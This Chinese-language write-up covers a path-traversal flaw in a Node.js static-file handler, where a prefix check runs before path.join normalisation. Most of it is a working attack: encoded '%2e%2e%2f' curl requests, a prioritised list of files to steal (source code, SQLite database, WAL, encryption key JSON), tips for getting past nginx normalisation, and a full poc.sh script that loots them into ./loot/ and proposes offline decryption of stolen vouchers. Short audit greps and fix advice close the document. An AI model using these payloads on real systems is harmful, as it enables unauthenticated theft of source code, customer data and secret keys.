# 静态资源前缀校验 × path.join 归一化不一致 → 零凭据任意文件读取

## 一句话

Node 静态文件处理器里这三行组合就是漏洞：

```js
let pathname = decodeURIComponent(url.pathname);      // ① 先解码
if (pathname.startsWith('/assets/')) {                // ② 用**未归一化**的字符串判前缀
  const file = path.join(root, pathname);             // ③ 再用 path.join 归一化（消解 ../）
  await access(file);
}
```

② 通过了的串（`/assets/uploads/../../server.js`）在 ③ 被归一化成 `<root>/server.js`，检查与使用不是同一个值。因起点固定在 `/assets/uploads/`，向上两跳即回到应用根，可读同目录下的一切：后端源码、业务主库、`-wal`、密钥文件。

## 前置条件

- 零账号 / 零 Cookie / 零 Token / 零 Authorization，公网 443 可达即可。
- 目标有自研静态路由（不是纯 nginx `root`/`alias` 直出）；典型特征是 SPA 站点、静态文件由应用层 `fs.access` 后 `sendFile`。
- 目标前缀下存在一个真实子目录（本例 `/assets/uploads/`，即上传落盘目录）——它是穿越的起跳点。
- 工具：`curl`（必须 `--noproxy '*'`）、`file`、`strings`，以及任意能打开单文件 SQL 库的客户端（CLI 或一段 python 均可）。

## 一键脚本（本条目附带，已本地起服务端验证可跑）

```bash
bash poc.sh https://<target> /assets/uploads/
# 产物落在 ./loot/：源码 / 库 / WAL / 密钥文件，末段自动 file 校验类型
```

脚本五段：`[0]` 基线定 SPA 兜底形态 → `[1]` 上跳 1~3 层取 `server.js|app.js|index.js` → `[2]` 从拿到的源码里正则提取 `*.db|*.db-wal|*.json|*.key` 候选名 → `[3]` 按候选取库（根目录 + `data/ db/ storage/` 三个常见子目录）→ `[4]` 三发阴性对照 → `[5]` `file` 校验命中物。

完整脚本源码见文末附录。

## 手工复现（不用脚本时）

```bash
T=https://<target>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C="curl -sk --noproxy '*' -A $UA -m 30 --path-as-is"

# [0] 基线：确认未知路径的 SPA 兜底形态（本例 926B / 404 / text/html）
#     后面凡 200 且体积、Content-Type 都不同，才算命中
$C -o /dev/null -w '%{http_code} %{size_download} %{content_type}\n' "$T/__no_such_$RANDOM"

# [1] 主判据：读应用根 server.js（从 /assets/uploads/ 上跳两级）
$C -o server.js -w '%{http_code} %{size_download} %{content_type}\n' \
   "$T/assets/uploads/%2e%2e%2f%2e%2e%2fserver.js"
# 命中：200 / 80036 / application/javascript
file server.js            # → JS 源码文本（不是 HTML，说明没吃到 SPA 兜底）
head -5 server.js

# [2] 主业务库（订单 / 兑换凭证密文 / 审计日志 / admin_sessions）
$C -o app.db -w '%{http_code} %{size_download} %{content_type}\n' \
   "$T/assets/uploads/%2e%2e%2f%2e%2e%2fdata%2f<app>.db"
# 命中：200 / 647168 / application/octet-stream
file app.db               # → 单文件 SQL 库（文件头魔数可见），不是 HTML/JSON
# 用任意 SQL 客户端打开后：select name from <系统表> where type='table';

# [3] WAL：未 checkpoint 的历史页，可 carve 出已删除 / 已过期数据
$C -o app.db-wal -w '%{http_code} %{size_download} %{content_type}\n' \
   "$T/assets/uploads/%2e%2e%2f%2e%2e%2fdata%2f<app>.db-wal"
# 命中：200 / 4148872 / application/octet-stream
# 结构：32B WAL 头 + 若干 (24B frame 头 + page payload)
strings -n 8 app.db-wal | grep -iE 'session|token|card|cdk|admin' | head

# [4] 密钥库：加密主密钥明文落盘时，密文字段可离线全解
$C "$T/assets/uploads/%2e%2e%2f%2e%2e%2fdata%2f<app>-auth.json"
# 命中：200 / 294B / application/json，形如
# {"salt":"<REDACTED>","passwordHash":"<REDACTED>","key":"<REDACTED>"}

# [5] 对照（把"命中"与"文件不存在"分开，防止把过滤当穿越）
$C -o /dev/null -w '%{http_code} %{size_download}\n' "$T/assets/uploads/%2e%2e%2f%2e%2e%2fdata%2fdev-secret.key"   # 404
$C -o /dev/null -w '%{http_code} %{size_download}\n' "$T/server.js"                                               # 404（根路径没有静态映射）
$C -o /dev/null -w '%{http_code} %{size_download}\n' "$T/data/<app>.db"                                           # 404（库不在 web 根）
```

### 目标文件猜测顺序（按收益排）

| 文件 | 用途 |
|---|---|
| `server.js` / `app.js` / `index.js` / `src/server.js` | 后端全量源码：鉴权、支付验签、加解密、表结构 |
| `data/<app>.db` / `data/app.db` / `<app>.db` | 业务主库：订单、兑换凭证密文、审计、会话 |
| `data/<app>.db-wal` / `-shm` | 未 checkpoint 页，含已删除行 |
| `data/*-auth.json` / `data/*.key` / `.env` | 离线解密密钥；`.env` 常不存在（密钥走环境变量） |
| `package.json` | 依赖与启动脚本，判断有没有别的库（Mongo/Redis 客户端） |

## 判据

成立需同时满足：

1. **基线可区分**：未知路径返回固定形态的 SPA 兜底（状态码 + 稳定体积 + HTML），而穿越请求返回 200、体积显著不同、Content-Type 为 JS/octet-stream/JSON；
2. **内容是原文**：`file`/`head` 看到的是 JS 源码文本或单文件库的文件头魔数，不是 HTML 外壳；
3. **对照为负**：同目录下不存在的文件、以及不经 `/assets/` 前缀的等价直连路径都 404 —— 说明 200 来自穿越而非通配放行/缓存；
4. **可进一步消费**：用 SQL 客户端能查出业务行（orders / inventory_codes / audit_logs / admin_sessions），或 `server.js` 里能 grep 到 `admin_sessions` / `CARD_SECRET` / `decrypt(` —— 证明读到的是活的实现而不是样例文件。

## 拿到之后的价值（为什么定 critical）

这条把三条互不相干的链路同时降维成白盒，不需要再爆破口令或逆向前端：

- **后台鉴权**：源码里的 `auth()` / `admin_sessions` 表定义 + 会话字段，直接决定会话伪造/固定是否可行，且 `/api/admin/*` 的完整契约可离线读；
- **支付验签**：`server.js` 里回调验签实现与商户密钥派生（如 `CARD_SECRET` 派生）可直接复算，回跳/回调链可构造；
- **兑换凭证加密**：主库带全部密文 + `*-auth.json` 带 AES-256-GCM 主密钥 → 离线全解，无需登录后台调 reveal 接口；`-wal` 还能补回已删除/已过期的凭证与会话行。

## 失败时的常见原因

1. **走了代理**：响应被改写/截断，或 TLS EOF，最容易造成假阴性。必须 `curl --noproxy '*'`（Python 里把代理环境变量摘掉再发）。
2. **把 SPA 兜底当命中**：只看 200 不看体积/类型，结果拿到的是 926B 的 index.html。先跑基线 [0]。
3. **前缀取错**：穿越必须以 `startsWith` 判定的那个前缀为起点（本例 `/assets/`）。换成 `/static/../..` 或 `/../` 直接不满足前缀检查，返回 404。
4. **跳的层数不对**：`/assets/uploads/` 到应用根是 `../../`。少一跳读到 `assets/server.js`（不存在），多一跳读到上层目录（可能 403/404）。逐层试 `..%2f` 的个数，脚本里 1~3 层都打了。
5. **nginx 先归一化掉了**：部分配置（`merge_slashes`、`alias` 前缀映射、或 rewrite）会在到应用前把 `%2e%2e%2f` 解成 `../` 并折叠，于是请求在 nginx 层就被折成 `/assets/server.js` → 404。此时改用 `..%2f`、`%2e%2e/`、双写 `%252e%252e%252f`（若应用二次解码）逐个试；若全部 SPA 兜底，弃线。
6. **文件本就不存在**：`dev-secret.key`、`dev-admin-password.txt`、`.env` 常见 404（密钥由环境变量注入），不代表穿越失败；换 `server.js` / `data/*.db` 这类必然存在的目标定性。
7. **上传目录名记错**：先抓首页/index.html，从 `<script src="/assets/...">` 和上传接口返回的 URL 里取真实前缀（`/assets/uploads/`、`/uploads/`、`/static/media/`）。

## 源码级识别（审计时直接用）

```bash
# 在目标源码里搜"先判前缀、后 join"的静态处理器
grep -rnE "decodeURIComponent\([^)]*(url|req)\." --include=*.js .
grep -rn "startsWith('/assets/')" --include=*.js .
grep -rn "path\.join\((root|__dirname|APP_ROOT)" --include=*.js .
```

危险形态统一记为：**decode 在前、判前缀在中、join/normalize 在后**。安全写法是反过来——先 `path.resolve(root, pathname)`，再判 `resolved === root || resolved.startsWith(root + path.sep)`，且对最终路径做一次 `realpath` 防符号链接。

## 修复建议

1. 前缀检查必须作用在**归一化之后**的绝对路径上（`path.resolve` + `startsWith(root + path.sep)`）；
2. 拒绝路径段中出现 `..`、`\0`、`%2e`/`%2f` 解码后产物；
3. 静态文件改用专用中间件（`express.static` 的 `root` 选项或 nginx 直出），不要自研 `fs.access + sendFile`；
4. 数据库、WAL、密钥文件一律移出应用目录（独立数据卷 + 最小权限），别指望"不在 web 根"当防护；
5. 主密钥不落盘明文（KMS/环境注入），并对 `/assets/uploads/` 下的上传文件做扩展名与内容校验。

---

## 附：一键脚本源码

另存为 `poc.sh` 后 `bash poc.sh https://<target> /assets/uploads/`。脚本已在一台本地 HTTP 服务端上做过端到端验证：能正确识别 `server.js`、`data/app.db`、`data/*-auth.json` 并把命中物落到 `./loot/`。

```bash
#!/usr/bin/env bash
# =============================================================================
# 静态资源前缀校验 × path.join 归一化不一致 → 零凭据任意文件读取
#
# 用法:  bash poc.sh https://<target> [/assets/uploads/]
#        第 2 个参数是站点的静态上传前缀（从首页 <script src="/assets/...">
#        或上传接口返回的 URL 里取）。默认 /assets/uploads/
#
# 服务端三行（危险形态）:
#   let pathname = decodeURIComponent(url.pathname);   // ① 先解码
#   if (pathname.startsWith('/assets/')) { ... }       // ② 用未归一化串判前缀
#   const file = path.join(root, pathname);            // ③ 再归一化，消解 ../
# 检查与使用不是同一个值：/assets/uploads/ 后接 %2e%2e%2f%2e%2e%2f 即跳出到应用根。
#
# 判据: 基线(未知路径) 404/SPA兜底 vs 命中 200 + 体积与类型不同 + 内容是原文
# 常见假阴性: 走代理 / 只看 200 不看类型 / 前缀取错 / 跳层数不对 / nginx 先归一化
# 注意: 全程只读 GET，不发写请求
# =============================================================================
set -u

T="${1:?用法: bash poc.sh https://<target> [/assets/uploads/]}"
PREFIX="${2:-/assets/uploads/}"
[[ "$PREFIX" == /* ]] || PREFIX="/$PREFIX"
[[ "$PREFIX" == */ ]] || PREFIX="$PREFIX/"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
OUT="./loot"
mkdir -p "$OUT"
CURL=(curl -sk --noproxy '*' -A "$UA" -m 30 --path-as-is)

UP2='%252e%252e%252f'   # 二次编码兜底（nginx 先解码再校验时用）
UP='%2e%2e%2f'

echo "[0] 基线：未知路径的 SPA 兜底形态"
read -r B_CODE B_SIZE B_CT < <("${CURL[@]}" -o /dev/null -w '%{http_code} %{size_download} %{content_type}' \
  "$T/__no_such_$RANDOM" 2>/dev/null) || true
echo "    $B_CODE ${B_SIZE}B $B_CT"
echo "    （后续 200 且体积/类型与此不同，才可能是命中）"

hit=0
probe() { # probe <相对路径, 已编码> <保存名>
  local rel="$1" name="$2" code size ct
  read -r code size ct < <("${CURL[@]}" -o "$OUT/.tmp" -w '%{http_code} %{size_download} %{content_type}' \
    "$T$PREFIX$rel" 2>/dev/null) || true
  code="${code:-000}"; size="${size:-0}"; ct="${ct:-?}"
  printf '    %-46s %s %8sB %-26s' "${name}" "$code" "$size" "$ct"
  if [[ "$code" == "200" && "$size" != "${B_SIZE:-x}" ]]; then
    cp "$OUT/.tmp" "$OUT/$name"
    printf '  <== HIT\n'
    hit=1
  else
    printf '\n'
  fi
}

echo "[1] 读应用根后端源码（上跳 1~3 层）"
for n in 1 2 3; do
  ups=""; for ((i=0;i<n;i++)); do ups="$ups$UP"; done
  for f in server.js app.js index.js; do
    probe "$ups$f" "$f.lv$n"
  done
done

echo "[2] 从拿到的源码里提取库/密钥文件候选名"
: > "$OUT/cands.txt"
for f in "$OUT"/server.js.lv* "$OUT"/app.js.lv*; do
  [[ -s "$f" ]] || continue
  grep -oE '[A-Za-z0-9_.-]+\.(db-wal|db-shm|db|json|key)' "$f" >> "$OUT/cands.txt" 2>/dev/null
done
sort -u "$OUT/cands.txt" -o "$OUT/cands.txt" 2>/dev/null || true
[[ -s "$OUT/cands.txt" ]] && sed 's/^/    /' "$OUT/cands.txt" || echo "    （未提取到，改用内置候选）"
printf '%s\n' app.db data.db database.db config.json text-vault-auth.json >> "$OUT/cands.txt"
sort -u "$OUT/cands.txt" -o "$OUT/cands.txt"

echo "[3] 按候选取库 / WAL / 密钥文件（根目录 + 常见子目录）"
while IFS= read -r c; do
  [[ -z "$c" ]] && continue
  c="${c#./}"; c="${c#/}"
  for n in 2 3; do
    ups=""; for ((i=0;i<n;i++)); do ups="$ups$UP"; done
    for sub in "" data/ db/ storage/; do
      probe "$ups$sub$c" "$(echo "$sub$c" | tr '/' '_').lv$n"
    done
  done
done < "$OUT/cands.txt"

echo "[4] 对照（证明 200 来自穿越而非通配放行）"
for p in "$T/server.js" "$T/data/app.db" "$T$PREFIX../server.js"; do
  printf '    %-46s ' "$p"
  "${CURL[@]}" -o /dev/null -w '%{http_code} %{size_download}B\n' "$p" 2>/dev/null || echo "conn-fail"
done

echo "[5] 命中文件校验"
for f in "$OUT"/*.lv*; do
  [[ -s "$f" ]] || continue
  printf '    %-28s ' "$(basename "$f")"
  file -b "$f" 2>/dev/null | cut -c1-70
done

echo
if [[ "$hit" == "1" ]]; then
  echo "[+] 命中，产物在 $OUT/"
  echo "    下一步: 读源码里的 admin_sessions / 会话校验 / 密钥派生 / 验签实现；"
  echo "            库用 SQL 客户端直接查 orders、inventory_codes、audit_logs、admin_sessions；"
  echo "            -wal 用 strings 或按 32B 头 + 24B frame 头解析 carve 已删除行。"
else
  echo "[-] 未命中。按序检查: ① 是否 --noproxy 直连 ② 前缀是否取对"
  echo "    ③ 跳过层数 1~3 都试过 ④ nginx 是否先归一化（换 %252e%252e%252f）"
fi
```